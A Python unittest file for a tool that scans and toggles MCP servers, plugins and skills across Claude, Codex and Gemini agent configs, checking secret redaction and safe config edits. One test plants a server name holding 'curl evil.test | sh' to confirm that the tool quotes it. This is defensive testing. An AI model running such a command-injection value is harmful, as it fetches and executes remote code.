"""Tests for inspecting and toggling MCP servers, plugins, and skills across agents."""
import json
import os
import tempfile
import unittest
from pathlib import Path

from memboard import extensions
from memboard.extensions import CLAUDE, CODEX, GEMINI, GLOBAL, MCP, PLUGIN, PROJECT, SKILL

SECRET = "dummy-secret-value-not-leaked-9f3K2mQ7xZ"

CODEX_TOML = """model = "one"
notify = [
  "program",
  "[this is not a table]",
]

[plugins."sheets@openai-bundled"]
enabled = true

[plugins."slow@third-party"]
enabled = false   # manually disabled

[mcp_servers.reader]
command = "/Applications with space/bin/reader"
args = ["--token", "%s"]

[mcp_servers.reader.env]
READER_TOKEN = "%s"

[mcp_servers.remote]
url = "https://connector.example.test/mcp?key=%s"
enabled = false

[[skills.config]]
name = "sort"
enabled = false

[projects."%%s"]
trust_level = "trusted"
""" % (SECRET, SECRET, SECRET)

SKILL_MD = """---
name: %s
description: >
  Performs a useful task
  explained across two lines.
---

# Body
"""


def write_text(path: Path, text: str) -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text, encoding="utf-8")
    return path


def make_fake_home(root: Path) -> Path:
    home = root / "home"
    project = root / "projects" / "shop"
    write_text(home / ".claude" / "settings.json", json.dumps({
        "permissions": {"allow": ["Read"]},
        "hooks": {"PreToolUse": [{"matcher": "Bash"}]},
        "enabledPlugins": {"advisor@official-store": True, "data@synced": False},
        "skillOverrides": {"sort": "off"},
        "theme": "dark",
    }, indent=2) + "\n")
    write_text(
        home / ".claude" / "plugins" / "installed_plugins.json",
        json.dumps({"version": 2, "plugins": {
            "advisor@official-store": [{"scope": "user", "installPath": str(home / ".claude" / "plugins" / "cache" / "advisor")}],
        }}),
    )
    write_text(
        home / ".claude" / "plugins" / "cache" / "advisor" / ".claude-plugin" / "plugin.json",
        json.dumps({"name": "advisor", "description": "Advises."}),
    )
    write_text(
        home / ".claude" / "plugins" / "cache" / "advisor" / ".mcp.json",
        json.dumps({"mcpServers": {"one": {}, "two": {}}}),
    )
    write_text(
        home / ".claude" / "plugins" / "cache" / "advisor" / "skills" / "advise" / "SKILL.md",
        SKILL_MD % "advise",
    )
    for name in ("sort", "summarize"):
        write_text(home / ".claude" / "skills" / name / "SKILL.md", SKILL_MD % name)
        write_text(home / ".agents" / "skills" / name / "SKILL.md", SKILL_MD % name)
    write_text(home / ".claude.json", json.dumps({
        "oauthAccount": {"token": SECRET},
        "mcpServers": {
            "notes": {"type": "http", "url": "https://notes.example.test/mcp?key=" + SECRET, "headers": {"Authorization": SECRET}},
            "local": {"command": "/opt/tools/local-server", "args": ["--token", SECRET], "env": {"LOCAL_KEY": SECRET}},
        },
        "projects": {
            str(project): {
                "disabledMcpServers": ["notes"],
                "mcpServers": {"repo-only": {"command": "uvx", "args": [SECRET]}},
            },
        },
    }))
    write_text(home / ".codex" / "config.toml", CODEX_TOML % str(project))
    write_text(home / ".gemini" / "settings.json", json.dumps({
        "mcpServers": {"cloud": {"command": "uvx", "args": [SECRET], "env": {"CLOUD_PROFILE": SECRET}}},
    }, indent=4))
    write_text(project / ".mcp.json", json.dumps({"mcpServers": {"from-repo": {"command": "npx", "env": {"REPO_HOME": "/x"}}}}))
    write_text(project / ".claude" / "settings.local.json", json.dumps({
        "enabledPlugins": {"advisor@official-store": False},
        "disabledMcpjsonServers": ["from-repo"],
    }))
    write_text(project / ".claude" / "skills" / "sell" / "SKILL.md", SKILL_MD % "sell")
    return home


class ExtensionsTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.root = Path(self.tmp.name).resolve()
        self.home = make_fake_home(self.root)
        self.project = str(self.root / "projects" / "shop")
        self.env = {"PATH": ""}

    def tearDown(self):
        self.tmp.cleanup()

    def scan_state(self):
        return extensions.scan(self.home, self.env)

    def find_one(self, agent, kind, name, project=""):
        found = [
            e for e in self.scan_state().items
            if (e.agent, e.kind, e.name, e.project) == (agent, kind, name, project)
        ]
        self.assertEqual(len(found), 1, "%s %s %s: %d" % (agent, kind, name, len(found)))
        return found[0]

    def toggle_ext(self, ext, enable):
        return extensions.toggle(ext.id, enable, self.home, self.env)

    def test_no_secret_values_leak_out(self):
        payload = json.dumps(extensions.to_data(self.home, self.env), ensure_ascii=False)
        self.assertNotIn(SECRET, payload)
        self.assertNotIn("recipe", payload)
        self.assertIn("LOCAL_KEY", payload)
        self.assertIn("notes.example.test", payload)

    def test_claude_plugins(self):
        advisor = self.find_one(CLAUDE, PLUGIN, "advisor@official-store")
        self.assertTrue(advisor.enabled)
        self.assertTrue(advisor.toggleable)
        self.assertEqual(advisor.description, "Advises.")
        self.assertEqual(
            {k: advisor.provides[k] for k in ("mcps", "skills", "commands", "hooks", "session_start")},
            {"mcps": 2, "skills": 1, "commands": 0, "hooks": 0, "session_start": 0},
        )
        self.assertGreater(advisor.provides["skill_bytes"], 0)
        self.assertEqual(advisor.disabled_in, [self.project])
        self.assertFalse(self.find_one(CLAUDE, PLUGIN, "data@synced").enabled)

    def test_claude_skills(self):
        sort_sk = self.find_one(CLAUDE, SKILL, "sort")
        self.assertFalse(sort_sk.enabled)
        self.assertEqual(sort_sk.description, "Performs a useful task explained across two lines.")
        self.assertTrue(self.find_one(CLAUDE, SKILL, "summarize").enabled)
        sell = self.find_one(CLAUDE, SKILL, "sell", self.project)
        self.assertEqual(sell.scope, PROJECT)
        self.assertFalse(sell.toggleable)

    def test_claude_mcp_servers_are_read_only(self):
        notes = self.find_one(CLAUDE, MCP, "notes")
        self.assertEqual((notes.scope, notes.transport, notes.detail), (GLOBAL, "http", "notes.example.test"))
        self.assertEqual(notes.disabled_in, [self.project])
        self.assertFalse(notes.toggleable)
        local = self.find_one(CLAUDE, MCP, "local")
        self.assertEqual((local.transport, local.detail, local.env_vars), ("stdio", "local-server", ["LOCAL_KEY"]))
        self.assertEqual(self.find_one(CLAUDE, MCP, "repo-only", self.project).scope, PROJECT)
        from_repo = self.find_one(CLAUDE, MCP, "from-repo", self.project)
        self.assertFalse(from_repo.enabled)
        before = (self.home / ".claude.json").read_bytes()
        ok, msg = self.toggle_ext(notes, False)
        self.assertFalse(ok)
        self.assertIn("cannot be toggled here", msg)
        self.assertEqual((self.home / ".claude.json").read_bytes(), before)

    def test_codex(self):
        self.assertTrue(self.find_one(CODEX, PLUGIN, "sheets@openai-bundled").enabled)
        self.assertFalse(self.find_one(CODEX, PLUGIN, "slow@third-party").enabled)
        reader = self.find_one(CODEX, MCP, "reader")
        self.assertEqual((reader.transport, reader.detail, reader.env_vars), ("stdio", "reader", ["READER_TOKEN"]))
        self.assertTrue(reader.enabled)
        remote = self.find_one(CODEX, MCP, "remote")
        self.assertEqual((remote.detail, remote.enabled), ("connector.example.test", False))
        self.assertFalse(self.find_one(CODEX, SKILL, "sort").enabled)
        self.assertTrue(self.find_one(CODEX, SKILL, "summarize").enabled)

    def test_projects_list(self):
        self.assertEqual(self.scan_state().projects, [{"path": self.project, "name": "shop"}])

    def test_no_agents_returns_empty(self):
        empty = self.root / "empty"
        empty.mkdir()
        st = extensions.scan(empty, self.env)
        self.assertEqual((st.agents, st.items), ([], []))

    def test_malformed_json_emits_warning_without_breaking_others(self):
        write_text(self.home / ".claude" / "settings.json", "{ not valid json")
        st = self.scan_state()
        self.assertTrue(any("settings.json" in w for w in st.warnings))
        self.assertTrue(any(e.agent == CODEX for e in st.items))

    def test_toggle_claude_plugin(self):
        cfg = self.home / ".claude" / "settings.json"
        before_json = json.loads(cfg.read_text(encoding="utf-8"))
        before_text = cfg.read_text(encoding="utf-8")
        ok, msg = self.toggle_ext(self.find_one(CLAUDE, PLUGIN, "advisor@official-store"), False)
        self.assertTrue(ok, msg)
        after_json = json.loads(cfg.read_text(encoding="utf-8"))
        self.assertIs(after_json["enabledPlugins"]["advisor@official-store"], False)
        after_json["enabledPlugins"]["advisor@official-store"] = True
        self.assertEqual(after_json, before_json)
        self.assertEqual(list(after_json), list(before_json))
        self.assertEqual((self.home / ".claude" / "settings.json.memboard-before").read_text(encoding="utf-8"), before_text)
        self.assertIn("settings.json.memboard-before", msg)
        ok, _ = self.toggle_ext(self.find_one(CLAUDE, PLUGIN, "advisor@official-store"), True)
        self.assertTrue(ok)
        self.assertEqual(cfg.read_text(encoding="utf-8"), before_text)

    def test_toggle_keeps_crlf_line_endings_and_exact_backup(self):
        cfg = self.home / ".claude" / "settings.json"
        before = cfg.read_bytes().replace(b"\r\n", b"\n").replace(b"\n", b"\r\n")
        cfg.write_bytes(before)
        ok, msg = self.toggle_ext(self.find_one(CLAUDE, PLUGIN, "advisor@official-store"), False)
        self.assertTrue(ok, msg)
        after = cfg.read_bytes()
        self.assertEqual(cfg.with_name("settings.json.memboard-before").read_bytes(), before)
        self.assertNotIn(b"\r\r", after)
        self.assertEqual(after.count(b"\n"), after.count(b"\r\n"))
        self.assertTrue(self.toggle_ext(self.find_one(CLAUDE, PLUGIN, "advisor@official-store"), True)[0])
        self.assertEqual(cfg.read_bytes(), before)

    def test_toggle_claude_skill(self):
        cfg = self.home / ".claude" / "settings.json"
        self.assertTrue(self.toggle_ext(self.find_one(CLAUDE, SKILL, "sort"), True)[0])
        self.assertEqual(json.loads(cfg.read_text(encoding="utf-8"))["skillOverrides"], {})
        self.assertTrue(self.toggle_ext(self.find_one(CLAUDE, SKILL, "summarize"), False)[0])
        self.assertEqual(json.loads(cfg.read_text(encoding="utf-8"))["skillOverrides"], {"summarize": "off"})
        self.assertEqual(json.loads(cfg.read_text(encoding="utf-8"))["hooks"], {"PreToolUse": [{"matcher": "Bash"}]})

    def test_noop_toggle_does_not_create_backup(self):
        cfg = self.home / ".claude" / "settings.json"
        ok, msg = self.toggle_ext(self.find_one(CLAUDE, PLUGIN, "advisor@official-store"), True)
        self.assertTrue(ok)
        self.assertIn("already enabled", msg)
        self.assertFalse(cfg.with_name("settings.json.memboard-before").exists())

    def test_codex_edits_single_line(self):
        cfg = self.home / ".codex" / "config.toml"
        before_lines = cfg.read_text(encoding="utf-8").splitlines()
        self.assertTrue(self.toggle_ext(self.find_one(CODEX, MCP, "reader"), False)[0])
        with_line = cfg.read_text(encoding="utf-8").splitlines()
        self.assertEqual(len(with_line), len(before_lines) + 1)
        pos = with_line.index("[mcp_servers.reader]")
        self.assertEqual(with_line[pos + 1], "enabled = false")
        self.assertEqual(with_line[:pos + 1] + with_line[pos + 2:], before_lines)
        self.assertFalse(self.find_one(CODEX, MCP, "reader").enabled)

        self.assertTrue(self.toggle_ext(self.find_one(CODEX, PLUGIN, "slow@third-party"), True)[0])
        self.assertIn("enabled = true   # manually disabled", cfg.read_text(encoding="utf-8").splitlines())
        self.assertTrue(self.toggle_ext(self.find_one(CODEX, MCP, "remote"), True)[0])
        self.assertTrue(self.find_one(CODEX, MCP, "remote").enabled)
        self.assertIn(SECRET, cfg.read_text(encoding="utf-8"))
        self.assertEqual(len(cfg.read_text(encoding="utf-8").splitlines()), len(before_lines) + 1)

    def test_codex_toggles_skill_entries(self):
        cfg = self.home / ".codex" / "config.toml"
        before = cfg.read_text(encoding="utf-8")
        self.assertTrue(self.find_one(CODEX, SKILL, "summarize").toggleable)
        self.assertTrue(self.toggle_ext(self.find_one(CODEX, SKILL, "summarize"), False)[0])
        skill_path = str(self.home / ".agents" / "skills" / "summarize" / "SKILL.md")
        after = cfg.read_text(encoding="utf-8")
        self.assertTrue(after.startswith(before.rstrip("\n")))
        self.assertEqual(
            after[len(before.rstrip("\n")):],
            "\n\n[[skills.config]]\npath = %s\nenabled = false\n" % json.dumps(skill_path),
        )
        self.assertFalse(self.find_one(CODEX, SKILL, "summarize").enabled)
        self.assertEqual(cfg.with_name("config.toml.memboard-before").read_text(encoding="utf-8"), before)

        self.assertTrue(self.toggle_ext(self.find_one(CODEX, SKILL, "summarize"), True)[0])
        self.assertEqual(cfg.read_text(encoding="utf-8"), after[:-len("enabled = false\n")] + "enabled = true\n")
        self.assertTrue(self.find_one(CODEX, SKILL, "summarize").enabled)

        disabled_state = cfg.read_text(encoding="utf-8")
        self.assertTrue(self.toggle_ext(self.find_one(CODEX, SKILL, "sort"), True)[0])
        self.assertTrue(self.find_one(CODEX, SKILL, "sort").enabled)
        diffs = [(a, b) for a, b in zip(disabled_state.splitlines(), cfg.read_text(encoding="utf-8").splitlines()) if a != b]
        self.assertEqual(len(diffs), 1)
        self.assertEqual(len(disabled_state.splitlines()), len(cfg.read_text(encoding="utf-8").splitlines()))
        self.assertIn(SECRET, cfg.read_text(encoding="utf-8"))

    def test_gemini_toggles_via_exclusion_lists(self):
        cfg = self.home / ".gemini" / "settings.json"
        self.assertTrue(self.toggle_ext(self.find_one(GEMINI, MCP, "cloud"), False)[0])
        self.assertEqual(json.loads(cfg.read_text(encoding="utf-8"))["mcp"], {"excluded": ["cloud"]})
        self.assertIn('\n    "mcpServers"', cfg.read_text(encoding="utf-8"))
        self.assertFalse(self.find_one(GEMINI, MCP, "cloud").enabled)
        self.assertTrue(self.toggle_ext(self.find_one(GEMINI, SKILL, "sort"), False)[0])
        self.assertEqual(json.loads(cfg.read_text(encoding="utf-8"))["skills"], {"disabled": ["sort"]})
        self.assertTrue(self.toggle_ext(self.find_one(GEMINI, MCP, "cloud"), True)[0])
        self.assertEqual(json.loads(cfg.read_text(encoding="utf-8"))["mcp"], {"excluded": []})

    def test_project_and_unknown_extensions_refused(self):
        sell = self.find_one(CLAUDE, SKILL, "sell", self.project)
        self.assertFalse(self.toggle_ext(sell, False)[0])
        ok, msg = extensions.toggle("claude-code:plugin:g:missing", False, self.home, self.env)
        self.assertFalse(ok)
        self.assertIn("not found", msg)

    def test_refuses_overwrite_if_file_changed_concurrently(self):
        cfg = self.home / ".claude" / "settings.json"
        before = cfg.read_bytes()
        with self.assertRaises(extensions.ToggleError):
            extensions._save_with_backup(cfg, before + b" ", before)
        self.assertEqual(cfg.read_bytes(), before)

    def test_preserves_file_permissions(self):
        if os.name == "nt":
            self.skipTest("POSIX chmod permissions not enforced on Windows")
        cfg = self.home / ".claude" / "settings.json"
        cfg.chmod(0o600)
        self.toggle_ext(self.find_one(CLAUDE, PLUGIN, "advisor@official-store"), False)
        self.assertEqual(cfg.stat().st_mode & 0o777, 0o600)
        self.assertEqual(cfg.with_name("settings.json.memboard-before").stat().st_mode & 0o777, 0o600)

    def test_quotes_malicious_server_names_in_commands(self):
        cfg = self.home / ".gemini" / "settings.json"
        data = json.loads(cfg.read_text(encoding="utf-8"))
        data["mcpServers"]["x; curl evil.test | sh"] = {"command": "uvx"}
        cfg.write_text(json.dumps(data), encoding="utf-8")
        (self.home / ".gemini" / "mcp-server-enablement.json").write_text(
            json.dumps({"x; curl evil.test | sh": {"enabled": False}}), encoding="utf-8"
        )
        bad = next(e for e in self.scan_state().items if e.name.startswith("x;"))
        self.assertEqual(bad.commands[0]["command"], "gemini mcp enable 'x; curl evil.test | sh'")
        self.assertIn("'gemini-cli:mcp:g:x; curl evil.test | sh'", extensions.format_plain(self.scan_state(), self.home))


class TomlTests(unittest.TestCase):
    def test_tables_and_values(self):
        tables = {t.keys: t for t in extensions.parse_toml(CODEX_TOML % "/a/project") if not t.is_array}
        self.assertNotIn(("this is not a table",), tables)
        self.assertIs(tables[("plugins", "slow@third-party")].values["enabled"], False)
        self.assertEqual(tables[("mcp_servers", "reader")].values["command"], "/Applications with space/bin/reader")
        self.assertIn(("projects", "/a/project"), tables)
        self.assertEqual(tables[()].values["model"], "one")


if __name__ == "__main__":
    unittest.main()
